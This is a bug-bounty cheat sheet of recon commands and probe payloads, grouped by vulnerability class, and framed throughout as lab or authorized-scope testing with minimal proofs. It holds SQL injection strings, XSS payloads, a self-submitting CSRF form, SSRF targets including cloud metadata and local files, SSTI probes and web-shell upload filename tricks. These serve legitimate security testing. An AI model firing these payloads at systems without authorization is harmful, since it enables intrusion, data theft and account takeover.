# Bug Bounty Cheat Sheet — payloads & commands

Quick reference for *what to type*, grouped by phase and vuln class. The
checklists (`recon-checklist.md`, `vuln-checklist.md`) say **what** to test; this
says **how**. The lessons in `../study/` explain **why**.

> Lab/authorized only. Every payload here is a *probe* — use the smallest safe
> proof, never a destructive one. Respect each target's `SCOPE.md` and rate limit.

---

## Recon

```bash
# subdomains (passive) -> live hosts -> triage
subfinder -d target.com -silent | httpx -silent -title -tech-detect -sc -o live.txt
# historical URLs
gau target.com | sort -u > urls.txt ; cat urls.txt | grep -Ei '\.(json|js|php|aspx)(\?|$)'
# content discovery
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt \
     -u https://host/FUZZ -mc 200,204,301,302,307,401,403 -fs 0
# parameter discovery
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
     -u 'https://host/page?FUZZ=1' -fs <baseline-size>
# JS secrets / endpoints
cat urls.txt | grep '\.js$' | httpx -silent | while read u; do curl -s "$u"; done \
  | grep -Eo '(https?://[^"]+|/[a-zA-Z0-9_/-]+|apikey|token|secret)'
# screenshots to triage fast
gowitness scan file -f live.txt
```

---

## Access control / IDOR / BOLA

```text
# swap IDs between two accounts (Burp Repeater), watch for cross-account reads
GET /api/users/1001/orders      -> try 1002, 1000, UUIDs from other sessions
# method/role tampering
GET -> POST/PUT/DELETE ; add ?admin=true ; X-Original-URL / X-Rewrite-URL
# forced browsing to privileged endpoints
/admin  /api/internal  /actuator  /debug
```
Proof: read ONE adjacent record you shouldn't. Trust sentence: *trusted the ID in the URL / the client-side role check.*

## SQL injection

```sql
'            "            `            -- break the query, watch for errors/changes
' OR '1'='1' -- -                       login/boolean bypass
' ORDER BY 3 -- -                       column count
' UNION SELECT 1,2,3 -- -                find reflected columns
' UNION SELECT NULL,@@version,NULL -- -  leak version
' AND SLEEP(5) -- -                      blind (time-based)
```
```bash
sqlmap -r req.txt --batch --dbs          # only after MANUAL confirmation + scope allows
```

## XSS

```html
<!-- find reflection with a marker first: zzqq123 -->
<script>alert(document.domain)</script>
"><img src=x onerror=console.log('xss-'+document.domain)>   <!-- attribute break-out -->
javascript:alert(1)                                         <!-- href/src sinks -->
<svg onload=alert(1)>                                       <!-- filter variety -->
```
Proof: `console.log`/`alert(document.domain)` — never cookie theft on real users.

## CSRF

```html
<form action="https://target/account/email" method="POST">
  <input name="email" value="attacker@evil.test">
</form><script>document.forms[0].submit()</script>
```
Check: state-changing POST, no/weak CSRF token, cookie-only auth (SameSite?).

## SSRF

```text
http://169.254.169.254/latest/meta-data/        # cloud metadata (AWS)
http://127.0.0.1:80/  http://localhost:8080/     # internal services
http://burpcollaborator-or-your-oob/             # blind SSRF detection
file:///etc/hostname                             # scheme abuse
# bypasses: decimal/hex IP, [::1], @-tricks, DNS rebinding
```
Proof: OOB callback or read one internal, non-sensitive resource.

## SSTI

```text
${7*7}  {{7*7}}  <%= 7*7 %>  #{7*7}      # 49 in output = template injection
{{7*'7'}}                                 # 7777777 (Jinja) vs 49 — fingerprints engine
```

## File upload

```text
shell.php / shell.phtml / shell.php.jpg   # extension tricks
Content-Type: image/jpeg + magic bytes    # type spoof
../../ in filename                         # path traversal on store
```

## Auth / session / JWT

```text
# JWT: alg=none, weak HMAC secret, kid injection
# session: fixation, predictable IDs, no rotation on login
# reset: token reuse/leak in Referer, host-header poisoning
# 2FA: response manipulation, backup-code brute, step skipping
```
Tools: `jwt_tool token`, Burp Repeater for reset/2FA flows.

## API (REST / GraphQL)

```bash
# GraphQL introspection
curl -s https://host/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{types{name fields{name}}}}"}' | jq .
# REST: mass assignment (add fields), BOLA (swap IDs), missing rate limits
# try: ?role=admin, extra JSON fields, verb tampering, /v1 vs /v2
```

## CORS

```bash
curl -s -I https://host/api -H 'Origin: https://evil.test' | grep -i access-control
# reflected Origin + Allow-Credentials:true = token theft
```

---

## Out-of-band / collaborator

Use Burp Collaborator or your own domain/DNS logger to catch blind SSRF, blind
XSS, and OOB SQLi. A DNS/HTTP hit proves server-side interaction with no payload
touching real users.

## Proof discipline (every finding)

- Smallest action that demonstrates impact; nothing destructive.
- One adjacent record / one callback / one `console.log` — then stop.
- Capture request + response + steps. Redact real data. Report via official channel.
